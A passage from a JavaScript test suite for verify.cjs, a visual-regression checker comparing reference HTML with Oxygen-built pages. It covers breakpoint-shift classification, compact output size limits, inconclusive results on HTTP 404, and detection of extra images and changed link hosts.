    await test('verify.cjs breakpoint probing without --report (warn vs <=1px info), clean remap info, selectBreakpointProbes cap, and compact width budgeting', async () => {
      // Unit test selectBreakpointProbes: dedupes, skips gate widths, caps ref CSS auto probes at 12
      const manyBoundaries = Array.from({ length: 15 }, (_, idx) => ({
        query: `(max-width: ${500 + idx * 30}px)`,
        kind: 'max',
        value: 500 + idx * 30,
        probes: [500 + idx * 30, 501 + idx * 30],
      }));
      const sel = verify.selectBreakpointProbes([], manyBoundaries, [1440, 1100, 900, 600, 390], 12);
      assert.strictEqual(sel.probes.length, 12, 'ref CSS auto probes must cap at 12');
      assert(!sel.probes.some((p) => [1440, 1100, 900, 600, 390].includes(p.width)));

      // Without --report: 767 -> 700 shift detected as warn
      const fBpWarn = writeHtml(tmp, 'vr-bp-warn.html', vRichHtml({ bp: 700 }));
      const rBpWarn = await verify.verifyPages({ reference: vRichRef, live: fBpWarn, widths: [1440, 900, 600], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rBpWarn.verdict, 'pass');
      assert.strictEqual(rBpWarn.summary.warnings, 1);
      assert(rBpWarn.findings.some((f) => f.kind === 'breakpoint_shift' && f.severity === 'warn' && f.widths.includes(767)));

      // Without --report: 767 -> 766 (<=1px shift) classified as info (0 warnings)
      const fBpInfo = writeHtml(tmp, 'vr-bp-info.html', vRichHtml({ bp: 766 }));
      const rBpInfo = await verify.verifyPages({ reference: vRichRef, live: fBpInfo, widths: [1440, 900, 600], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rBpInfo.verdict, 'pass');
      assert.strictEqual(rBpInfo.summary.warnings, 0, `<=1px shift must be info, not warn: ${JSON.stringify(rBpInfo.findings)}`);
      assert(rBpInfo.summary.info >= 1 && rBpInfo.findings.some((f) => f.kind === 'breakpoint_shift' && f.severity === 'info'));

      // With --report: a remap that had NO difference still emits an explicit "probed, no difference" info entry
      const cleanRemapReport = path.join(tmp, 'clean-remap.json');
      fs.writeFileSync(
        cleanRemapReport,
        JSON.stringify({
          breakpoint_remaps: [
            {
              original_query: '(max-width: 860px)',
              oxygen_breakpoint: 'breakpoint_phone_landscape',
              oxygen_media_query: '@media (max-width: 767px)',
              diff_range_px: [768, 860],
              probe_width: 814,
            },
          ],
        }),
        'utf8'
      );
      const fSame = writeHtml(tmp, 'vr-same.html', vRichHtml());
      const rCleanRemap = await verify.verifyPages({
        reference: vRichRef,
        live: fSame,
        widths: [1440, 600],
        reportPath: cleanRemapReport,
        pixelThresholdPct: 2,
        heightThresholdPct: 2,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rCleanRemap.verdict, 'pass');
      assert(
        rCleanRemap.findings.some((f) => f.kind === 'breakpoint_shift' && f.severity === 'info' && f.live.includes('probed, no difference')),
        `expected explicit probed-no-difference entry; got: ${JSON.stringify(rCleanRemap.findings)}`
      );

      // Compact output budgeting: 17 explicit widths + 30 findings stays <= 2048B and NEVER crowds out findings to 1!
      const bigWidths = {};
      for (let i = 0; i < 17; i += 1) {
        bigWidths[String(400 + i * 60)] = { pass: i > 0, px_pct: i === 0 ? 5.2 : 0.1, ht_pct: 0, ht_px: 0, overflow: false };
      }
      const bigFindings = Array.from({ length: 30 }, (_, i) => ({
        severity: i < 5 ? 'blocker' : 'visual',
        kind: i < 5 ? 'text_mismatch' : 'style_mismatch',
        widths: [1440],
        selector: `section > p:nth-of-type(${i + 1})`,
        oxygen_node_id: 100 + i,
        property: 'color',
        ref: 'rgb(0,0,0)',
        live: 'rgb(255,0,0)',
      }));
      const bigCompact = verify.buildCompactVerdict({
        verdict: 'fail',
        summary: { gate_widths_passed: 16, gate_widths_total: 17, max_pixel_mismatch_pct: 5.2, max_height_diff_pct: 0, blockers: 5, style_findings: 25, warnings: 0, info: 0, a11y: 0, findings_count: 30, first_failure: 'text_mismatch' },
        widths: bigWidths,
        findings: bigFindings,
      });
      assert(Buffer.byteLength(JSON.stringify(bigCompact), 'utf8') <= verify.COMPACT_BYTE_LIMIT);
      assert(bigCompact.findings.length >= 5, `widths must not crowd out findings; only kept ${bigCompact.findings.length}`);
      assert(bigCompact.widths['400'] && bigCompact.widths['400'].pass === false, 'failing width must be prioritized');
      assert(bigCompact.truncated_widths > 0);
    });

    await test('verify.cjs returns inconclusive on HTTP >= 400 and on empty Oxygen content root', async () => {
      // 1. Empty content root (even with tall body/pageHeight) -> inconclusive
      const fEmptyRoot = writeHtml(tmp, 'vr-empty-root.html', `<!doctype html><html><head><style>
        body { min-height: 900px; background: #fff; }
      </style></head><body><main id="oxy-main"></main></body></html>`);
      const rEmpty = await verify.verifyPages({
        reference: vRichRef,
        live: fEmptyRoot,
        widths: [1440],
        pixelThresholdPct: 2,
        heightThresholdPct: 2,
        hideSelectors: [],
        offline: true,
      });
      assert.strictEqual(rEmpty.verdict, 'inconclusive', `empty Oxygen root must be inconclusive; got ${rEmpty.verdict}`);

      // 2. Local HTTP 404 server -> inconclusive + CLI exit code 2 (use async spawn so server event loop isn't blocked!)
      const srv = http.createServer((_req, res) => {
        res.writeHead(404, { 'Content-Type': 'text/plain' });
        res.end('Not found');
      });
      await new Promise((resolve) => srv.listen(0, '127.0.0.1', resolve));
      const { port } = srv.address();
      try {
        const cli404 = await new Promise((resolve, reject) => {
          const child = spawn(
            process.execPath,
            [path.join(SCRIPTS_DIR, 'verify.cjs'), vRichRef, `http://127.0.0.1:${port}/missing`, '--widths', '1440'],
            { stdio: ['ignore', 'pipe', 'pipe'] }
          );
          let stdout = '';
          let stderr = '';
          child.stdout.on('data', (c) => { stdout += c; });
          child.stderr.on('data', (c) => { stderr += c; });
          child.on('error', reject);
          child.on('close', (code) => resolve({ status: code, stdout, stderr }));
        });
        assert.strictEqual(cli404.status, 2, `HTTP 404 should exit 2 (inconclusive), got ${cli404.status}; stderr=${cli404.stderr}`);
        const parsed = JSON.parse(cli404.stdout);
        assert.strictEqual(parsed.verdict, 'inconclusive');
        assert(parsed.reason.includes('HTTP 404'), `expected HTTP 404 in reason; got: ${parsed.reason}`);
      } finally {
        await new Promise((resolve) => srv.close(resolve));
      }
    });

    await test('M3 regression: extra visible image, image newly wrapped in link, and differing link host are blockers (Oxygen synthetic wrappers do not false-positive)', async () => {
      const m3Ref = writeHtml(tmp, 'm3-ref.html', `<!doctype html><html><head><style>
        body { margin: 0; font-family: sans-serif; }
        .w { padding: 40px; }
      </style></head><body><div class="w">
        <h1>Pricing</h1>
        <p>Simple plans for every team.</p>
        <img src="${SVG_LOGO_BLUE}" alt="logo" width="40" height="40">
        <p>Contact <a href="/contact">us</a> or visit <a href="https://good.example/docs">docs</a>.</p>
        <button>Sign Up</button>
      </div></body></html>`);

      // 1. Extra visible image -> blocker extra_image
      const m3ExtraImg = writeHtml(tmp, 'm3-extra-img.html', `<!doctype html><html><head><style>
        body { margin: 0; font-family: sans-serif; }
        .w { padding: 40px; }
      </style></head><body><main id="oxy-main"><div class="w">
        <h1>Pricing</h1>
        <p>Simple plans for every team.</p>
        <div class="oxy-image"><img src="${SVG_LOGO_BLUE}" alt="logo" width="40" height="40"></div>
        <p>Contact <a href="/contact">us</a> or visit <a href="https://good.example/docs">docs</a>.</p>
        <button>Sign Up</button>
        <img src="${SVG_LOGO_RED}" alt="" width="40" height="40" style="position:absolute;top:0;right:0">
      </div></main></body></html>`);
      const rExtraImg = await verify.verifyPages({ reference: m3Ref, live: m3ExtraImg, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rExtraImg.verdict, 'fail', 'extra visible image must fail');
      assert(rExtraImg.findings.some((f) => f.severity === 'blocker' && f.kind === 'extra_image'), `expected blocker extra_image: ${JSON.stringify(rExtraImg.findings)}`);

      // 2. Image newly wrapped in link (relative and external host) -> blocker extra_link (and link_host_mismatch for foreign host)
      const m3ImgLinkExt = writeHtml(tmp, 'm3-img-link-ext.html', `<!doctype html><html><head><style>
        body { margin: 0; font-family: sans-serif; }
        .w { padding: 40px; }
      </style></head><body><main id="oxy-main"><div class="w">
        <h1>Pricing</h1>
        <p>Simple plans for every team.</p>
        <a href="https://evil.example/"><img src="${SVG_LOGO_BLUE}" alt="logo" width="40" height="40"></a>
        <p>Contact <a href="/contact">us</a> or visit <a href="https://good.example/docs">docs</a>.</p>
        <button>Sign Up</button>
      </div></main></body></html>`);
      const rImgLinkExt = await verify.verifyPages({ reference: m3Ref, live: m3ImgLinkExt, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rImgLinkExt.verdict, 'fail', 'image newly wrapped in external link must fail');
      assert(rImgLinkExt.findings.some((f) => f.severity === 'blocker' && f.kind === 'extra_link'), `expected blocker extra_link: ${JSON.stringify(rImgLinkExt.findings)}`);
      assert(rImgLinkExt.findings.some((f) => f.severity === 'blocker' && f.kind === 'link_host_mismatch'), `expected blocker link_host_mismatch: ${JSON.stringify(rImgLinkExt.findings)}`);

      const m3ImgLinkRel = writeHtml(tmp, 'm3-img-link-rel.html', `<!doctype html><html><head><style>
        body { margin: 0; font-family: sans-serif; }
        .w { padding: 40px; }
      </style></head><body><main id="oxy-main"><div class="w">
        <h1>Pricing</h1>
        <p>Simple plans for every team.</p>
        <a href="/promo"><img src="${SVG_LOGO_BLUE}" alt="logo" width="40" height="40"></a>
        <p>Contact <a href="/contact">us</a> or visit <a href="https://good.example/docs">docs</a>.</p>
        <button>Sign Up</button>
      </div></main></body></html>`);
      const rImgLinkRel = await verify.verifyPages({ reference: m3Ref, live: m3ImgLinkRel, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rImgLinkRel.verdict, 'fail', 'image newly wrapped in relative link must fail');
      assert(rImgLinkRel.findings.some((f) => f.severity === 'blocker' && f.kind === 'extra_link'));

      // 3. Link whose host differs from reference -> blocker link_host_mismatch
      const m3HostDiff = writeHtml(tmp, 'm3-host-diff.html', `<!doctype html><html><head><style>
        body { margin: 0; font-family: sans-serif; }
        .w { padding: 40px; }
      </style></head><body><main id="oxy-main"><div class="w">
        <h1>Pricing</h1>
        <p>Simple plans for every team.</p>
        <img src="${SVG_LOGO_BLUE}" alt="logo" width="40" height="40">
        <p>Contact <a href="/contact">us</a> or visit <a href="https://evil.example/docs">docs</a>.</p>
        <button>Sign Up</button>
      </div></main></body></html>`);
      const rHostDiff = await verify.verifyPages({ reference: m3Ref, live: m3HostDiff, widths: [1440], pixelThresholdPct: 2, heightThresholdPct: 2, hideSelectors: [], offline: true });
      assert.strictEqual(rHostDiff.verdict, 'fail');
      assert(rHostDiff.findings.some((f) => f.severity === 'blocker' && f.kind === 'link_host_mismatch'));

      // 4. Oxygen synthetic wrappers (.oxy-image, href-less .oxy-text-link for <button>) MUST NOT false-positive
      const m3OxyClean = writeHtml(tmp, 'm3-oxy-clean.html', `<!doctype html><html><head><style>
        body { margin: 0; font-family: sans-serif; }
        .w { padding: 40px; }
        .oxy-text-link { display: inline-block; padding: 1px 6px; border: 2px outset buttonborder; background: rgb(239, 239, 239); color: buttontext; font: 400 13.3333px Arial; }
      </style></head><body><main id="oxy-main"><div class="w">
        <h1>Pricing</h1>
        <p>Simple plans for every team.</p>
        <div class="oxy-image"><img src="${SVG_LOGO_BLUE}" alt="logo" width="40" height="40"></div>
        <p>Contact <a class="oxy-text-link" href="/contact">us</a> or visit <a class="oxy-text-link" href="https://good.example/docs">docs</a>.</p>
        <a class="oxy-text-link">Sign Up</a>
      </div></main></body></html>`);
      const rOxyClean = await verify.verifyPages({ reference: m3Ref, live: m3OxyClean, widths: [1440], pixelThresholdPct: 5, heightThresholdPct: 5, hideSelectors: [], offline: true });
      assert.strictEqual(
        rOxyClean.findings.filter((f) => f.severity === 'blocker').length,
        0,
        `Oxygen synthetic wrappers must not emit blockers: ${JSON.stringify(rOxyClean.findings)}`
      );
    });

    await test('Item 10 regression: pixel_mismatch summary.first_failure names width, diff image path, and topmost differing vertical band', async () => {
      const pxRef = writeHtml(tmp, 'px10-ref.html', `<!doctype html><html><body style="margin:0;background:#ffffff">
        <div style="height:240px;background:#ffffff"></div>
      </body></html>`);
      const pxLive = writeHtml(tmp, 'px10-live.html', `<!doctype html><html><body style="margin:0;background:#ffffff">
        <div style="margin-top:80px;height:160px;background:#ef4444"></div>
      </body></html>`);
      const outDir = path.join(tmp, 'px10-verify');
      const r = await verify.verifyPages({
        reference: pxRef,
        live: pxLive,
        widths: [900],
        pixelThresholdPct: 2.0,
        heightThresholdPct: 50.0,
        hideSelectors: [],
        offline: true,
        outDir,
      });
      assert.strictEqual(r.verdict, 'fail');
      const expectedDiffPath = path.join(outDir, 'diff-900.png');
      assert(fs.existsSync(expectedDiffPath), `expected diff image at ${expectedDiffPath}`);
      assert(r.summary.first_failure && r.summary.first_failure.includes('900px'), `first_failure must name width: ${r.summary.first_failure}`);
      assert(r.summary.first_failure.includes(expectedDiffPath), `first_failure must name diff path: ${r.summary.first_failure}`);
      assert(r.summary.first_failure.includes('y=80-239px'), `first_failure must name topmost differing vertical band: ${r.summary.first_failure}`);
      const compact = verify.buildCompactVerdict(r);
      assert(Buffer.byteLength(JSON.stringify(compact), 'utf8') <= verify.COMPACT_BYTE_LIMIT);
      assert(compact.summary.first_failure.includes('900px') && compact.summary.first_failure.includes(expectedDiffPath));
    });
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }

  console.log(`\nSkill tests complete: ${passed} passed, ${failed} failed.`);
  if (failed > 0) process.exit(1);
}

runAll().catch((err) => {
  console.error(err && err.stack ? err.stack : err);
  process.exit(1);
});
